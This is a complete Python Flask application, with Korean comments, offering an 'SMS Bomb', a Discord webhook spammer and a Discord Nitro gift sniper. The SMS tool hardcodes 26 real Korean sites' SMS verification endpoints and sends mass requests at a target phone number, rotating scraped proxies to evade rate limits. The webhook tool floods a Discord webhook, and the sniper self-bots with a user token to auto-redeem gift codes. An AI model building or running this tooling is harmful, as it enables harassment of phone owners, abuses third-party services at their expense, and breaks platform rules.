from flask import Flask, request, jsonify, render_template_string
import asyncio
import aiohttp
import random
import re
import os
import uuid
from urllib.parse import urlencode

app = Flask(__name__)

RUNNING_STATE = {"sms": False, "webhook": False, "nitro": False}

HTML = """
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Ultimate Toolkit 6767</title>
<style>
    body { background-color: #111; color: #fff; font-family: system-ui, sans-serif; margin: 0; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
    .container { width: 100%; max-width: 440px; padding: 20px; box-sizing: border-box; }
    h1 { font-size: 24px; text-align: center; margin-bottom: 20px; color: #ff2d2d; }
    .tabs { display: flex; margin-bottom: 20px; border-bottom: 1px solid #333; }
    .tab { flex: 1; text-align: center; padding: 10px; cursor: pointer; color: #888; font-weight: bold; }
    .tab.active { color: #ff2d2d; border-bottom: 2px solid #ff2d2d; }
    .tab-content { display: none; }
    .tab-content.active { display: block; }
    .input-group { margin-bottom: 15px; }
    label { display: block; margin-bottom: 5px; font-size: 14px; color: #aaa; }
    input, textarea { width: 100%; padding: 12px; background-color: #222; border: 1px solid #333; border-radius: 6px; color: #fff; font-size: 16px; box-sizing: border-box; outline: none; }
    textarea { height: 80px; resize: none; font-family: monospace; font-size: 12px; }
    input:focus, textarea:focus { border-color: #ff2d2d; }
    .btn-group { display: flex; gap: 10px; }
    .btn { flex: 1; padding: 14px; background-color: #ff2d2d; color: #fff; border: none; border-radius: 6px; font-size: 16px; font-weight: bold; cursor: pointer; transition: 0.3s; }
    .btn:hover { background-color: #e60000; box-shadow: 0 0 15px rgba(255, 45, 45, 0.6); }
    .btn:active { background-color: #cc0000; }
    .btn:disabled { background-color: #555; cursor: not-allowed; }
    .btn-stop { background-color: #333; border: 1px solid #ff2d2d; color: #ff2d2d; display: none; }
    .btn-stop:hover { background-color: #ff2d2d; color: #fff; }
    .terminal { margin-top: 20px; background-color: #000; border: 1px solid #333; border-radius: 6px; padding: 10px; height: 200px; overflow-y: auto; font-family: monospace; font-size: 12px; color: #0f0; white-space: pre-wrap; }
</style>
</head>
<body>
    <div class="container">
        <h1>Ultimate Toolkit 6767</h1>
        <div class="tabs">
            <div class="tab active" onclick="switchTab('sms')">SMS Bomb</div>
            <div class="tab" onclick="switchTab('webhook')">Webhook</div>
            <div class="tab" onclick="switchTab('nitro')">Nitro Sniper</div>
        </div>

        <div id="sms" class="tab-content active">
            <div class="input-group"><label>Target Phone</label><input type="text" id="phone" placeholder="01012345678"></div>
            <div class="input-group"><label>Request Count (존나 높게 설정해라)</label><input type="number" id="sms_count" value="300"></div>
            <div class="input-group"><label>Proxies (유료 프록시 넣으면 자동으로 무료 프록시 긁어서 섞음)</label><textarea id="proxies" placeholder="user:pass@45.38.187.97:6814"></textarea></div>
            <div class="btn-group">
                <button class="btn" id="sms-btn" onclick="runTool('sms', '/api/sms', {phone: document.getElementById('phone').value, count: document.getElementById('sms_count').value, proxies: document.getElementById('proxies').value})">Execute</button>
                <button class="btn btn-stop" id="sms-stop" onclick="stopTool('sms')">STOP</button>
            </div>
        </div>

        <div id="webhook" class="tab-content">
            <div class="input-group"><label>Webhook URL</label><input type="text" id="webhook_url" placeholder="https://discord.com/api/webhooks/..."></div>
            <div class="input-group"><label>Message</label><input type="text" id="webhook_msg" value="6767"></div>
            <div class="input-group"><label>Request Count</label><input type="number" id="webhook_count" value="50"></div>
            <div class="btn-group">
                <button class="btn" id="webhook-btn" onclick="runTool('webhook', '/api/webhook', {url: document.getElementById('webhook_url').value, msg: document.getElementById('webhook_msg').value, count: document.getElementById('webhook_count').value})">Execute</button>
                <button class="btn btn-stop" id="webhook-stop" onclick="stopTool('webhook')">STOP</button>
            </div>
        </div>

        <div id="nitro" class="tab-content">
            <div class="input-group"><label>Your Discord Token</label><input type="text" id="nitro_token" placeholder="MTE..."></div>
            <div class="input-group"><label>Channel ID to Snipe</label><input type="text" id="nitro_channel" placeholder="1234567890"></div>
            <div class="btn-group">
                <button class="btn" id="nitro-btn" onclick="runTool('nitro', '/api/nitro', {token: document.getElementById('nitro_token').value, channel: document.getElementById('nitro_channel').value})">Start</button>
                <button class="btn btn-stop" id="nitro-stop" onclick="stopTool('nitro')">STOP</button>
            </div>
        </div>
        <div class="terminal" id="log">Ready...</div>
    </div>

    <script>
        function switchTab(tabId) {
            document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
            document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
            event.target.classList.add('active');
            document.getElementById(tabId).classList.add('active');
            document.getElementById('log').innerText = 'Ready...';
        }
        async function runTool(tool, endpoint, data) {
            const logBox = document.getElementById('log');
            const runBtn = document.getElementById(tool + '-btn');
            const stopBtn = document.getElementById(tool + '-stop');
            logBox.innerText = 'Starting... (프록시 수집 중일 수 있음)';
            runBtn.disabled = true; runBtn.innerText = "Running...";
            stopBtn.style.display = 'block';
            try {
                const res = await fetch(endpoint, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(data) });
                const result = await res.json();
                if (res.ok) { logBox.innerText = result.log; } else { logBox.innerText = `[-] Error: ${result.error}`; }
            } catch (err) { logBox.innerText = `[-] Network Error: ${err.message}`; }
            finally { 
                runBtn.disabled = false; runBtn.innerText = "Execute"; 
                stopBtn.style.display = 'none';
            }
        }
        async function stopTool(tool) {
            document.getElementById('log').innerText += "\\n[!] 중지 요청 보냄...";
            await fetch('/api/stop/' + tool, { method: 'POST' });
        }
    </script>
</body>
</html>
"""

def split_phone(phone):
    clean = re.sub(r'[^0-9]', '', phone)
    return {
        "plain": clean,
        "dashed": f"{clean[:3]}-{clean[3:7]}-{clean[7:]}",
        "p1": clean[:3],
        "p2": clean[3:7],
        "p3": clean[7:]
    }

# 🔥 무료 프록시 자동 수집기
async def fetch_free_proxies():
    print("긁어오는 중...")
    urls = [
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt"
    ]
    proxies = []
    async with aiohttp.ClientSession() as session:
        for url in urls:
            try:
                async with session.get(url, timeout=10) as r:
                    if r.status == 200:
                        text = await r.text()
                        lines = text.strip().split('\n')
                        for line in lines:
                            line = line.strip()
                            if line and ':' in line and not line.startswith('#'):
                                proxies.append(line)
            except Exception as e:
                pass
    return list(set(proxies)) # 중복 제거

class ProxyPool:
    def __init__(self, proxies):
        self.queue = asyncio.Queue()
        self.stats = {p: {"fails": 0, "cooldown": 0} for p in proxies}
        for p in proxies:
            self.queue.put_nowait(p)
        self.lock = asyncio.Lock()

    async def get(self):
        while True:
            proxy = await self.queue.get()
            async with self.lock:
                now = asyncio.get_event_loop().time()
                if self.stats[proxy]["cooldown"] <= now:
                    return proxy
                else:
                    self.queue.put_nowait(proxy)
                    await asyncio.sleep(0.1)

    def put(self, proxy, success):
        self.queue.put_nowait(proxy)
        asyncio.create_task(self._update_stats(proxy, success))

    async def _update_stats(self, proxy, success):
        async with self.lock:
            now = asyncio.get_event_loop().time()
            if success:
                self.stats[proxy]["fails"] = 0
            else:
                self.stats[proxy]["fails"] += 1
                if self.stats[proxy]["fails"] >= 3:
                    self.stats[proxy]["cooldown"] = now + 30
                    self.stats[proxy]["fails"] = 0

ENDPOINTS = [
    {"name": "mimi", "url": "https://www.miminemarket.com/Mypage/SendSmsTokenNum", "method": "POST", "type": "json", "payload": lambda p: {"sc_type": "6", "sc_htel1": p['p1'], "sc_htel2": p['p2'], "sc_htel3": p['p3']}, "success": lambda r, t: r == 200 and '"result":"ok"' in t},
    {"name": "noble", "url": "https://www.nnoble.co.kr/html/_include/send_sms.php", "method": "POST", "type": "form", "payload": lambda p: {"phone": p['dashed'], "type": "join"}, "success": lambda r, t: r == 200},
    {"name": "iamhere", "url": "https://www.iamhere.co.kr/member/hp_auth.asp", "method": "POST", "type": "form", "payload": lambda p: {"hp": p['plain'], "isTeacher": "1"}, "success": lambda r, t: r == 200},
    {"name": "oasis", "url": lambda p: f"https://www.oasis.co.kr/join/sendOtp/{p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200},
    {"name": "shopma", "url": "https://www.shopma.net/memjoin/epwsend.asp", "method": "POST", "type": "form", "payload": lambda p: {"phone": p['dashed'], "gub": "pe", "mobEm": "0", "cjumin1": "2011-01-01", "cname": ""}, "success": lambda r, t: r == 200},
    {"name": "motnany", "url": "https://asia-northeast3-motnanymarket.cloudfunctions.net/motnanyApi/auth/phone", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.motnany.com", "Referer": "https://www.motnany.com/"}},
    {"name": "farmerstore", "url": "https://www.farmerstore88.com/Mypage/SendSmsTokenNum", "method": "POST", "type": "json", "payload": lambda p: {"sc_type": "5", "sc_htel1": p['p1'], "sc_htel2": p['p2'], "sc_htel3": p['p3']}, "success": lambda r, t: r == 200 and '"result":"ok"' in t, "headers": {"Origin": "https://www.farmerstore88.com", "Referer": "https://www.farmerstore88.com/"}},
    {"name": "kurly", "url": "https://api.kurly.com/member/proxy/member-main/v1/member/sign-up/send/auth-code", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p['plain']}, "success": lambda r, t: r in (200, 204), "headers": {"Origin": "https://www.kurly.com"}},
    {"name": "encp", "url": "https://shop-api.e-ncp.com/authentications", "method": "POST", "type": "json", "payload": lambda p: {"notiAccount": p['plain'], "memberNo": None, "usage": "JOIN", "memberName": "", "type": "SMS"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.e-ncp.com", "Referer": "https://www.e-ncp.com/"}},
    {"name": "eyoumall", "url": lambda p: f"https://www.eyoumall.co.kr/shop/member/join_chk.php?type=hp_chk&sms_phone={p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200, "headers": {"Referer": "https://www.eyoumall.co.kr/", "Origin": "https://www.eyoumall.co.kr"}},
    {"name": "uglyus", "url": "https://api.uglyus.co.kr/users/send-validation", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['plain']}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://uglyus.co.kr", "Referer": "https://uglyus.co.kr/"}},
    {"name": "8dogam", "url": "https://api.8dogam.com/web/verifications/sms", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.8dogam.com", "Referer": "https://www.8dogam.com/"}},
    {"name": "idus", "url": "https://www.idus.com/v2/api/aggregator/v1/user/cellphone/authentication", "method": "POST", "type": "json", "payload": lambda p: {"cellphone": p['dashed'], "from_seller": "0", "only_auth": "1", "platform": "web"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.idus.com", "Referer": "https://www.idus.com/"}},
    {"name": "snaps", "url": "https://kr-www-api.snaps.com/v1/account/user/join/certificate/sms", "method": "POST", "type": "json", "payload": lambda p: {"cellPhoneNumber": p['dashed']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.snaps.com", "Referer": "https://www.snaps.com/"}},
    {"name": "fruitsfamily", "url": "https://web-server.production.fruitsfamily.com/graphql", "method": "POST", "type": "json", "payload": lambda p: {"operationName": "requestIdentificationV2", "query": "query requestIdentificationV2($phone: String!) {\n  requestIdentificationV2(phone: $phone)\n}", "variables": {"phone": p['plain']}}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.fruitsfamily.com", "Referer": "https://www.fruitsfamily.com/"}},
    {"name": "boribori", "url": "https://apix.boribori.co.kr/member/auth/nonMem", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['dashed'], "siteCd": "2", "countryCd": "001", "langCd": "001", "deviceCd": "001", "mandM": "b_bori_pc_seo"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.boribori.co.kr", "Referer": "https://www.boribori.co.kr/"}},
    {"name": "giftishow", "url": lambda p: f"https://mobilecs.giftishow.co.kr/user/sendAuthNum?user_tel_num={p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200, "headers": {"Referer": "https://www.giftishow.co.kr/", "Origin": "https://www.giftishow.co.kr"}},
    {"name": "goobneshop", "url": "https://api.goobneshop.co.kr/api/public/phone/auth/member/send", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.goobneshop.co.kr", "Referer": "https://www.goobneshop.co.kr/"}},
    {"name": "ikea", "url": "https://kr.accounts.ikea.com/cim/kr/ko/v2/passwordless/start", "method": "POST", "type": "json", "payload": lambda p: {"flow": "PWDLESS_LOGIN_PHONE", "username": p['plain'], "consumer": "OWF", "phoneNumber": f"+82{p['plain'][1:]}"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.ikea.com", "Referer": "https://www.ikea.com/kr/ko/"}},
    {"name": "wingeat", "url": "https://api.wingeat.com/api/auth/sms/send", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wingeat.com", "Referer": "https://www.wingeat.com/"}},
    {"name": "wivismall", "url": "https://www.wivismall.com/customer/certno/send", "method": "POST", "type": "json", "payload": lambda p: {"cellPhnno": p['dashed'], "certnoSendGb": "JOIN", "certType": "MOBILE"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wivismall.com", "Referer": "https://www.wivismall.com/"}},
    {"name": "posty", "url": "https://posty.kr/api/graphql/SendMobileAuthenticationToken", "method": "POST", "type": "json", "payload": lambda p: {"query": "mutation SendMobileAuthenticationToken($input: SendMobileAuthenticationTokenInput!) { sendMobileAuthenticationToken(input: $input) }", "variables": {"input": {"mobile_number": p['plain']}}}, "success": lambda r, t: r == 200 and "errors" not in t, "headers": {"Origin": "https://posty.kr", "Referer": "https://posty.kr/auth/authenticate-mobile"}},
    {"name": "lookpin", "url": "https://api.lookpin.co.kr/api/v3/sms-auth", "method": "POST", "type": "json", "payload": lambda p: {"phone_number": p['plain'], "app_hash": None, "country_code": None}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.lookpin.co.kr", "Referer": "https://www.lookpin.co.kr/", "lookpin-app-version": "2.18.18", "lookpin-platform": "Web-Renewal"}},
    {"name": "frip", "url": "https://identity.frip.co.kr/validation/phone/request", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p['plain']}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://www.frip.co.kr", "Referer": "https://www.frip.co.kr/"}},
    {"name": "cjonstyle", "url": "https://mapi.cjonstyle.com/api/member/join/sendSmsAuthNo", "method": "POST", "type": "json", "payload": lambda p: {"hpNo": p['plain']}, "success": lambda r, t: r == 200},
    {"name": "gmarket", "url": "https://member.gmarket.co.kr/member/join/smsAuthSend.do", "method": "POST", "type": "form", "payload": lambda p: {"hpNum": p['plain']}, "success": lambda r, t: r == 200}
]

async def run_sms(phone, count, proxy_text):
    logs = []
    RUNNING_STATE["sms"] = True
    
    # 🔥 유저가 넣은 유료 프록시
    raw_proxies = [p.strip() for p in proxy_text.split('\n') if p.strip()]
    
    # 🔥 무료 프록시 자동 수집해서 합치기
    logs.append("[*] 무료 프록시 수집 중...")
    free_proxies = await fetch_free_proxies()
    all_proxies = list(set(raw_proxies + free_proxies)) # 중복 제거
    
    logs.append(f"[*] 총 {len(all_proxies)}개 프록시 로드 완료 (유료: {len(raw_proxies)} / 무료: {len(free_proxies)})")
    
    pool = ProxyPool(all_proxies) if all_proxies else None
    # 동시 요청 수는 프록시 개수에 비례 (최대 200개로 제한)
    sem = asyncio.Semaphore(min(len(all_proxies), 200) if all_proxies else 20)
    
    p = split_phone(phone)

    async def send_one(session, i, ep):
        if not RUNNING_STATE["sms"]: return
        async with sem:
            if not RUNNING_STATE["sms"]: return
            
            proxy = None
            raw_proxy = None
            if pool:
                raw_proxy = await pool.get()
                proxy = f"http://{raw_proxy}" if '@' in raw_proxy else f"http://{raw_proxy}"
            
            success = False
            try:
                headers = {
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
                    "Accept": "application/json, text/plain, */*"
                }
                if "headers" in ep: headers.update(ep["headers"])
                
                url = ep["url"](p) if callable(ep["url"]) else ep["url"]
                payload = ep["payload"](p)
                
                req_type = ep.get("type", "json")
                if req_type == "json":
                    headers["Content-Type"] = "application/json"
                    kwargs = {"json": payload}
                elif req_type == "form":
                    headers["Content-Type"] = "application/x-www-form-urlencoded"
                    kwargs = {"data": urlencode(payload)}
                else:
                    kwargs = {"params": payload}

                if ep["method"] == "GET":
                    async with session.get(url, headers=headers, proxy=proxy, timeout=5, **kwargs) as r:
                        status = r.status
                        text = (await r.read()).decode('utf-8', errors='ignore')
                else:
                    async with session.post(url, headers=headers, proxy=proxy, timeout=5, **kwargs) as r:
                        status = r.status
                        text = (await r.read()).decode('utf-8', errors='ignore')

                is_success = ep["success"](status, text)
                
                if is_success:
                    logs.append(f"[+] {i+1}/{count} [{ep['name']}] 진짜 성공! (문자 확인)")
                    success = True
                else:
                    logs.append(f"[-] {i+1} [{ep['name']}] Failed: {status}")
                    if status in (403, 429):
                        success = False
                    else:
                        success = True 
                        
            except asyncio.TimeoutError:
                success = False
            except Exception as e:
                success = False
            finally:
                if pool and raw_proxy:
                    pool.put(raw_proxy, success)
                    
            await asyncio.sleep(random.uniform(0.01, 0.05))

    async with aiohttp.ClientSession() as session:
        tasks = [send_one(session, i, random.choice(ENDPOINTS)) for i in range(int(count))]
        await asyncio.gather(*tasks)
        
    if not RUNNING_STATE["sms"]: logs.append("\n[-] 작업 중지됨.")
    RUNNING_STATE["sms"] = False
    return "\n".join(logs)

async def run_webhook(url, msg, count):
    logs = []
    RUNNING_STATE["webhook"] = True
    sem = asyncio.Semaphore(50) 
    async def send_one(session, i):
        if not RUNNING_STATE["webhook"]: return
        async with sem:
            if not RUNNING_STATE["webhook"]: return
            try:
                async with session.post(url, json={"content": msg}, timeout=5) as r:
                    if r.status in (200, 204): logs.append(f"[+] {i+1}/{count} OK")
                    elif r.status == 429:
                        data = await r.json()
                        wait = data.get("retry_after", 1.0)
                        logs.append(f"[!] {i+1} Rate limited. Wait {wait}s")
                        await asyncio.sleep(wait)
                    else: logs.append(f"[-] {i+1} Failed: HTTP {r.status}")
            except Exception as e: logs.append(f"[-] {i+1} Error: {type(e).__name__}")
            await asyncio.sleep(random.uniform(0.01, 0.05))
    async with aiohttp.ClientSession() as session:
        tasks = [send_one(session, i) for i in range(int(count))]
        await asyncio.gather(*tasks)
    if not RUNNING_STATE["webhook"]: logs.append("\n[-] 작업 중지됨.")
    RUNNING_STATE["webhook"] = False
    return "\n".join(logs)

async def run_nitro(token, channel_id):
    logs = []
    RUNNING_STATE["nitro"] = True
    headers = {"Authorization": token, "User-Agent": "Mozilla/5.0"}
    url = f"https://discord.com/api/v9/channels/{channel_id}/messages?limit=10"
    async with aiohttp.ClientSession() as session:
        logs.append(f"[*] Polling channel {channel_id} for Nitro...")
        seen = set()
        for _ in range(50):
            if not RUNNING_STATE["nitro"]: break
            try:
                async with session.get(url, headers=headers, timeout=5) as r:
                    if r.status == 200:
                        msgs = await r.json()
                        for m in msgs:
                            if m['id'] not in seen:
                                seen.add(m['id'])
                                match = re.search(r"(?:discord\.gift/|discord\.com/gifts/|discordapp\.com/gifts/)([A-Za-z0-9_-]{16,24})", m.get('content', ''))
                                if match:
                                    code = match.group(1)
                                    logs.append(f"[!] Found gift code: {code}")
                                    claim_url = f"https://discord.com/api/v9/entitlements/gift-codes/{code}/redeem"
                                    async with session.post(claim_url, headers=headers, json={}) as cr:
                                        if cr.status == 200: logs.append(f"[+] CLAIMED {code}!")
                                        else: logs.append(f"[-] Failed to claim {code}: {cr.status}")
            except Exception as e: logs.append(f"[!] Error: {e}")
            await asyncio.sleep(2)
    if not RUNNING_STATE["nitro"]: logs.append("\n[-] 작업 중지됨.")
    RUNNING_STATE["nitro"] = False
    return "\n".join(logs)

@app.route('/')
def index(): return render_template_string(HTML)
@app.route('/api/sms', methods=['POST'])
def api_sms():
    data = request.json
    return jsonify({"log": asyncio.run(run_sms(data['phone'], data['count'], data.get('proxies', '')))})
@app.route('/api/webhook', methods=['POST'])
def api_webhook():
    data = request.json
    return jsonify({"log": asyncio.run(run_webhook(data['url'], data['msg'], data['count']))})
@app.route('/api/nitro', methods=['POST'])
def api_nitro():
    data = request.json
    return jsonify({"log": asyncio.run(run_nitro(data['token'], data['channel']))})
@app.route('/api/stop/<tool>', methods=['POST'])
def api_stop(tool):
    if tool in RUNNING_STATE:
        RUNNING_STATE[tool] = False
        return jsonify({"status": "stopping"})
    return jsonify({"error": "invalid tool"}), 400

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
